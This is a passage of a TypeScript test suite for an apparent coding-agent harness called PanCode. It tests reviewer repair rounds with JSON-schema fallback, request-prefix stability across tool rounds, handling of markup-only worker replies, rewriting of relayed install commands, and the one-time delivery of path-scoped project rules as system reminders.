		// Item 7: the repair round ships no tools and binds the reply to the verifier schema.
		strictEqual((bodies[2]?.tools ?? []).length, 0);
		strictEqual(bodies[2]?.response_format?.type, "json_schema");
		ok(bodies[2]?.response_format?.json_schema?.schema?.properties?.verdict !== undefined);
	});

	test("a model without schema support keeps the prompt-only repair with its tools", { timeout: 15_000 }, async () => {
		const { result, bodies } = await runReviewer([read, { text: MARKDOWN_REVIEW }, { text: REPORT }], "none");
		strictEqual(result.exitCode, 0);
		strictEqual(bodies[2]?.response_format, undefined);
		ok((bodies[2]?.tools ?? []).length > 0, "an advisory repair keeps its tools");
		ok(JSON.stringify(bodies[1]?.messages.at(-1)).includes("[result contract: verifier-report]"));
	});

	test("a server that refuses the schema gets the same round once without it", { timeout: 15_000 }, async () => {
		const { result, bodies } = await runReviewer(
			[
				read,
				{ text: MARKDOWN_REVIEW },
				{ status: 400, error: "400 response_format json_schema is not supported" },
				{ text: REPORT },
			],
			"json-schema",
		);
		strictEqual(result.exitCode, 0);
		strictEqual(bodies.length, 4);
		strictEqual(bodies[2]?.response_format?.type, "json_schema");
		strictEqual(bodies[3]?.response_format, undefined);
		strictEqual((bodies[3]?.tools ?? []).length, 0);
	});

	test("each tool round extends the previous request byte for byte, its reminder included (Astra #5)", {
		timeout: 15_000,
	}, async () => {
		const { result, bodies } = await runReviewer([read, read, { text: REPORT }], "none");
		strictEqual(result.exitCode, 0);
		strictEqual(bodies.length, 3);
		const previous = bodies[1]?.messages ?? [];
		deepStrictEqual(bodies[2]?.messages.slice(0, previous.length), previous);
		ok(JSON.stringify(bodies[2]?.messages.at(-1)).includes("[result contract: verifier-report]"));
	});

	test("a capped reporting worker whose locked replies are only tool-call markup fails as missing output", {
		timeout: 15_000,
	}, async () => {
		const markup = { text: '<tool_call>\n{"name":"read","arguments":{"path":"plan.md"}}\n</tool_call>' };
		const { result, bodies, events } = await runReviewer([read, read, markup, markup], "none", {
			toolCalls: 1,
			hardCap: 1,
			ceiling: 1,
			contract: false,
		});
		const outcomes = events.filter((event) => event.type === "pancode_run_outcome");
		strictEqual(result.exitCode, 1, JSON.stringify(outcomes));
		strictEqual(bodies.length, 4, "the markup-only reply is re-prompted exactly once");
		const outcome = outcomes.at(-1) as { payload?: { outcomeCode?: string; detail?: string } } | undefined;
		strictEqual(outcome?.payload?.outcomeCode, "worker_final_output_missing");
		ok(outcome?.payload?.detail?.includes("only tool-call markup"), outcome?.payload?.detail);
	});
});

describe("host tools remedy relay", () => {
	describe("host tools remedy relay", () => {
		it("rewrites a relayed worker frame to the host-side install command", () => {
			const message =
				"The copilot-sdk runtime needs @github/copilot-sdk@1.0.26. Run: pancode programs install copilot-sdk. This installs a separate component at /home/u/c/copilot-sdk/1.0.26; it does not change PanCode's installation.";
			const frame = { type: "agent_end", detail: { errorMessage: message, lines: [message] }, count: 1 };
			const relayed = hostComponentRemedyEvent(frame, "loop");
			const text = JSON.stringify(relayed);
			doesNotMatch(text, /Run: pancode programs install copilot-sdk/);
			match(text, /pancode fleet hosts programs install loop copilot-sdk --yes/);
			deepStrictEqual(frame.detail.lines, [message]);
			deepStrictEqual(relayed.count, 1);
		});
	});
});

describe("worker scoped rules delivery (S2)", () => {
	type Body = { messages: Array<{ role: string; content?: unknown }> };

	test("worker spec carries omitted scoped handbook unit and delivers it once at the next batch boundary", {
		timeout: 15_000,
	}, async () => {
		const env = await isolatePancodeEnv("pancode-worker-scoped-rules-");
		const project = join(env.dir, "project");
		mkdirSync(join(project, "src", "core"), { recursive: true });
		mkdirSync(join(project, ".pancode", "rules"), { recursive: true });
		writeFileSync(join(project, "src", "core", "defaults.ts"), "export const x = 1;\n");
		writeFileSync(join(project, "src", "other.ts"), "export const y = 2;\n");
		const handbookSource = [
			"# Fixture",
			"",
			"## Hard invariants",
			"- Keep checks green.",
			"",
			"## Change recipes",
			"- Settings key in `src/core/defaults.ts`: update defaults and validator together.",
			"",
		].join("\n");
		const handbookPath = join(project, "PANCODE.md");
		writeFileSync(handbookPath, handbookSource);
		writeFileSync(
			join(project, ".pancode", "rules", "defaults.md"),
			["---", "paths:", "  - src/core/defaults.ts", "---", "Validate every new settings key in defaults.", ""].join("\n"),
		);

		const previousCwd = process.cwd();
		const bodies: Body[] = [];
		let worker: WorkerRunHandle | undefined;
		let model: Awaited<ReturnType<typeof startScriptedModel>> | undefined;
		try {
			const base = dispatchStubContext();
			const contextContract: Partial<ContextContract> = {
				renderPromptContext: () => ({
					text: handbookSource,
					pancodeMd: null,
					warnings: [],
					handbookFiles: [handbookPath],
					handbookSources: [{ path: handbookPath, source: handbookSource }],
					supportFragments: [],
				}),
			};
			const ctx: DomainContext = {
				bus: base.bus,
				getContract<N extends DomainName>(name: N): DomainContractMap[N] | undefined {
					if (name === "context") return contextContract as DomainContractMap[N];
					return base.getContract(name);
				},
			};
			let observed: Record<string, unknown> | undefined;
			const bundle = makeDispatchBundle(ctx, {
				spawnWorker: (spec) => {
					observed = JSON.parse(JSON.stringify(spec)) as Record<string, unknown>;
					throw new Error("fixture launch reached");
				},
			});
			await bundle.extension.start();
			try {
				await rejects(
					bundle.contract.dispatch({
						agentId: "coder",
						task: "Inspect src/other.ts.",
						executionRole: "builder",
						requestOrigin: "internal",
						cwd: project,
					}),
					/fixture launch/u,
				);
			} finally {
				await bundle.extension.stop?.();
			}
			if (observed === undefined) throw new Error("no WorkerSpec reached launch");
			const parsed = parseWorkerSpec(observed);
			const scopedRules = parsed.scopedRules ?? [];
			strictEqual(scopedRules.length, 2, JSON.stringify(scopedRules));
			const handbookRule = scopedRules.find((rule) => rule.id.startsWith("handbook:"));
			ok(handbookRule, JSON.stringify(scopedRules));
			match(handbookRule.pointer ?? "", /"PANCODE\.md" section "Change recipes"/);
			ok(!JSON.stringify(parsed.dynamicPromptMessages).includes("update defaults and validator together"));
			throws(
				() => parseWorkerSpec({ ...observed, scopedRules: [{ ...handbookRule, extra: true }] }),
				/WorkerSpec\.scopedRules\[0\]/u,
			);

			const readOther = [{ name: "read", arguments: JSON.stringify({ path: "src/other.ts" }) }];
			const readDefaults = [{ name: "read", arguments: JSON.stringify({ path: "src/core/defaults.ts" }) }];
			process.chdir(project);
			model = await startScriptedModel([readOther, readDefaults, readDefaults, { text: "done" }], (body) =>
				bodies.push(body as Body),
			);
			worker = startWorkerRun(
				{
					...model.input,
					agentId: "coder",
					systemPrompt: "Inspect files.",
					task: "Read the files.",
					allowedTools: ["read"],
					budget: { mode: "advisory", toolCalls: 10, synthesis: true, hardCap: 20 },
					product: "orientation",
					readOnly: true,
					cwd: project,
					scopedRules,
				},
				() => {},
			);
			const result = await worker.promise;
			strictEqual(result.exitCode, 0);
			strictEqual(bodies.length, 4);

			const reminderMessages = (body: Body | undefined) =>
				(body?.messages ?? []).filter(
					(message) =>
						message.role === "user" &&
						JSON.stringify(message.content).includes("# Project rules for files in working context"),
				);
			// Non-matching read delivers nothing.
			strictEqual(reminderMessages(bodies[1]).length, 0);
			// First matching read delivers the omitted unit and rule once at the next batch boundary.
			const delivered = reminderMessages(bodies[2]);
			strictEqual(delivered.length, 1);
			const deliveredText = JSON.stringify(delivered[0]?.content);
			ok(deliveredText.includes("<system-reminder>"), deliveredText);
			ok(deliveredText.includes("update defaults and validator together"), deliveredText);
			ok(deliveredText.includes("Validate every new settings key in defaults."), deliveredText);
			// Second matching read adds no duplicate reminder.
			strictEqual(reminderMessages(bodies[3]).length, 1);
		} finally {
			worker?.abort();
			await worker?.promise;
			await model?.close();
			process.chdir(previousCwd);
			env.restore();
		}
	});
});
